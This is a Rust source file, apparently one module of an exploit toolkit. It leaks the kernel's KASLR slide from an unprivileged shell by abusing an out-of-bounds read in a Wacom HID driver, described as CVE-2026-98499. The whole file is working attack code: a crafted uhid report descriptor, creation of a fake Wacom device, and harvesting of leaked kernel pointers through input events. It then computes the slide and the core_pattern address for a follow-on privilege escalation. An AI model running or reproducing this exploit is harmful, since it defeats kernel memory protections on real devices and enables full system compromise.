//! Unprivileged KASLR-slide leak, ported in Rust from our private
//! CVE-2026-98499 PoC (cve-98499-own).  The 98499 OOB read in
//! wacom_wac_pen_serial_enforce() is used purely as an info-leak primitive:
//! a crafted uhid report descriptor declares a field with a large maxusage
//! and Report Count 1, so the driver extracts 32-bit words past the
//! received report inside the uhid_device allocation and emits them through
//! /dev/input/eventN as MSC_SERIAL values.
//!
//! Usage indices (from the 98499 PoC):
//!   1096/1097 -> uhid_device.waitq.head.next low/high  (heap pointer)
//!   2288/2289 -> uhid_device.worker.func low/high      (text pointer)
//!
//! The slide is text - LINKED_UHID_ADD_WORKER (link-time address for the
//! g142 6.12.58 vendor build).  Runs as shell (uid 2000; groups uhid,input).

use crate::ffi::*;
use std::io::{Read, Write};
use std::os::raw::c_int;
use std::os::unix::fs::OpenOptionsExt;

pub const UHID_EVENT_SIZE: usize = 4376;
const O_CLOEXEC: i32 = 0o2000000;

const UHID_DESTROY: u32 = 1;
const UHID_START: u32 = 2;
const UHID_GET_REPORT: u32 = 9;
const UHID_GET_REPORT_REPLY: u32 = 10;
const UHID_CREATE2: u32 = 11;
const UHID_INPUT2: u32 = 12;
const UHID_SET_REPORT: u32 = 13;
const UHID_SET_REPORT_REPLY: u32 = 14;

const LINKED_UHID_ADD_WORKER: u64 = 0xffffffc080ea4a74;

const RDESC: [u8; 53] = [
    0x05, 0x0D, 0x09, 0x02, 0xA1, 0x01, 0x05, 0x0D, 0x09, 0x20, 0xA1, 0x00,
    0x85, 0x01, 0x05, 0x0D, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x08,
    0x95, 0x01, 0x81, 0x02, 0x05, 0x0D, 0x1A, 0x00, 0x01, 0x2A, 0x00, 0x00,
    0x09, 0x5B, 0x15, 0x00, 0x27, 0xFF, 0xFF, 0xFF, 0x7F, 0x75, 0x20, 0x95,
    0x01, 0x81, 0x02, 0xC0, 0xC0,
];

fn build_rdesc(idx: u32) -> [u8; 53] {
    let mut d = RDESC;
    let max = 0x0100 + idx - 1;
    d[34] = (max & 0xFF) as u8;
    d[35] = ((max >> 8) & 0xFF) as u8;
    d
}

fn put_u16(buf: &mut [u8], off: usize, v: u16) {
    buf[off..off + 2].copy_from_slice(&v.to_le_bytes());
}
fn put_u32(buf: &mut [u8], off: usize, v: u32) {
    buf[off..off + 4].copy_from_slice(&v.to_le_bytes());
}
fn get_u16(buf: &[u8], off: usize) -> u16 {
    u16::from_le_bytes([buf[off], buf[off + 1]])
}
fn get_u32(buf: &[u8], off: usize) -> u32 {
    u32::from_le_bytes([buf[off], buf[off + 1], buf[off + 2], buf[off + 3]])
}

fn uhid_create(rd: &[u8]) -> Option<std::fs::File> {
    let mut ev = [0u8; UHID_EVENT_SIZE];
    put_u32(&mut ev, 0, UHID_CREATE2);
    let name = b"cve-2026-98499";
    ev[4..4 + name.len()].copy_from_slice(name);
    // create2: name[128] phys[64] uniq[64] rd_size u16 bus u16
    //          vendor/product/version/country u32, rd_data[4096]
    put_u16(&mut ev, 4 + 256, rd.len() as u16);
    put_u16(&mut ev, 4 + 258, 0x03); // UHID_BUS_USB
    put_u32(&mut ev, 4 + 260, 0x056A); // WACOM_VID
    put_u32(&mut ev, 4 + 264, 0x0001); // WACOM_PID_GENERIC
    ev[4 + 276..4 + 276 + rd.len()].copy_from_slice(rd);
    let mut f = match std::fs::OpenOptions::new()
        .read(true)
        .write(true)
        .custom_flags(O_CLOEXEC | O_NONBLOCK)
        .open("/dev/uhid")
    {
        Ok(f) => f,
        Err(e) => {
            eprintln!("[hidleak] open /dev/uhid failed: {e}");
            return None;
        }
    };
    if let Err(e) = f.write_all(&ev) {
        eprintln!("[hidleak] UHID_CREATE2 write failed: {e} (event_size={UHID_EVENT_SIZE})");
        return None;
    }
    Some(f)
}

/// Service pending uhid events; true once UHID_START was seen.
fn uhid_service(f: &mut std::fs::File) -> bool {
    let mut started = false;
    let mut r = [0u8; UHID_EVENT_SIZE];
    loop {
        match f.read(&mut r) {
            Ok(n) if n == UHID_EVENT_SIZE => {
                let t = get_u32(&r, 0);
                match t {
                    UHID_START => started = true,
                    UHID_GET_REPORT => {
                        let mut w = [0u8; UHID_EVENT_SIZE];
                        put_u32(&mut w, 0, UHID_GET_REPORT_REPLY);
                        put_u32(&mut w, 4, get_u32(&r, 4)); // id
                        put_u16(&mut w, 8, 0); // err
                        put_u16(&mut w, 10, 0); // size
                        let _ = f.write_all(&w);
                    }
                    UHID_SET_REPORT => {
                        let mut w = [0u8; UHID_EVENT_SIZE];
                        put_u32(&mut w, 0, UHID_SET_REPORT_REPLY);
                        put_u32(&mut w, 4, get_u32(&r, 4)); // id
                        put_u16(&mut w, 8, 0); // err
                        let _ = f.write_all(&w);
                    }
                    _ => {}
                }
            }
            _ => break,
        }
    }
    started
}

fn scan_events() -> Vec<std::fs::File> {
    let mut v = Vec::new();
    if let Ok(rd) = std::fs::read_dir("/dev/input") {
        for e in rd.flatten() {
            let name = e.file_name();
            let name = name.to_string_lossy();
            if !name.starts_with("event") {
                continue;
            }
            if let Ok(f) = std::fs::OpenOptions::new()
                .read(true)
                .custom_flags(O_CLOEXEC | O_NONBLOCK)
                .open(e.path())
            {
                v.push(f);
            }
        }
    }
    v
}

fn send_input(f: &mut std::fs::File) -> bool {
    let mut ev = [0u8; UHID_EVENT_SIZE];
    put_u32(&mut ev, 0, UHID_INPUT2);
    put_u16(&mut ev, 4, 6);
    ev[6] = 0x01; // Report ID 1
    ev[7] = 0x01; // InRange = 1
    f.write_all(&ev).is_ok()
}

fn collect_serial(files: &mut [std::fs::File], ms: i32) -> u32 {
    let mut pfds: Vec<PollFd> = files
        .iter()
        .map(|f| {
            use std::os::unix::io::AsRawFd;
            PollFd {
                fd: f.as_raw_fd(),
                events: POLLIN,
                revents: 0,
            }
        })
        .collect();
    if pfds.is_empty() {
        return 0;
    }
    let n = unsafe { poll(pfds.as_mut_ptr(), pfds.len() as u64, ms) };
    if n <= 0 {
        return 0;
    }
    let mut buf = [0u8; 24];
    for (i, f) in files.iter_mut().enumerate() {
        if pfds[i].revents & POLLIN == 0 {
            continue;
        }
        while let Ok(k) = f.read(&mut buf) {
            if k != 24 {
                break;
            }
            let typ = get_u16(&buf, 16);
            let code = get_u16(&buf, 18);
            let value = get_u32(&buf, 20) as i32;
            if typ == 0x04 && code == 0x04 && value != 0 {
                return value as u32;
            }
        }
    }
    0
}

fn leak_one(idx: u32) -> u32 {
    let rd = build_rdesc(idx);
    let mut uf = match uhid_create(&rd) {
        Some(f) => f,
        None => return 0,
    };
    for _ in 0..50 {
        if uhid_service(&mut uf) {
            break;
        }
        unsafe {
            let ts = Timespec {
                sec: 0,
                nsec: 20_000_000,
            };
            let _ = nanosleep(&ts, std::ptr::null_mut());
        }
    }
    unsafe {
        let ts = Timespec {
            sec: 0,
            nsec: 150_000_000,
        };
        let _ = nanosleep(&ts, std::ptr::null_mut());
    }
    let mut evs = scan_events();
    eprintln!("[hidleak] idx={idx} uhid_ok start_seen events={}", evs.len());
    let mut val = 0u32;
    for _ in 0..12 {
        if val != 0 {
            break;
        }
        if !send_input(&mut uf) {
            break;
        }
        uhid_service(&mut uf);
        val = collect_serial(&mut evs, 30);
    }
    let mut d = [0u8; UHID_EVENT_SIZE];
    put_u32(&mut d, 0, UHID_DESTROY);
    let _ = uf.write_all(&d);
    eprintln!("[hidleak] idx={idx} val=0x{val:08x}");
    val
}

fn check_ptr(v: u64) -> bool {
    v != 0 && (v >> 48) == 0xffff
}

/// Returns (slide, heap_ptr, text_ptr) or None.
pub fn leak_slide() -> Option<(u64, u64, u64)> {
    let hlo = leak_one(1096) as u64;
    let hhi = leak_one(1097) as u64;
    let tlo = leak_one(2288) as u64;
    let thi = leak_one(2289) as u64;
    let heap = (hhi << 32) | hlo;
    let text = (thi << 32) | tlo;
    if !check_ptr(heap) || !check_ptr(text) {
        return None;
    }
    let slide = text.wrapping_sub(LINKED_UHID_ADD_WORKER);
    if slide % 0x20_0000 != 0 {
        return None;
    }
    Some((slide, heap, text))
}

pub fn kaslrleak() {
    println!("[kaslrleak] uid={} (needs shell: groups uhid,input)", unsafe {
        getuid()
    });
    match leak_slide() {
        Some((slide, heap, text)) => {
            println!("[kaslrleak] heap=0x{heap:016x} text=0x{text:016x}");
            println!("[kaslrleak] slide=0x{slide:x} OK (2MB aligned)");
            println!(
                "[kaslrleak] core_pattern.mode=0x{:x}",
                0xffffffc082633decu64.wrapping_add(slide)
            );
        }
        None => println!("[kaslrleak] leak failed"),
    }
}
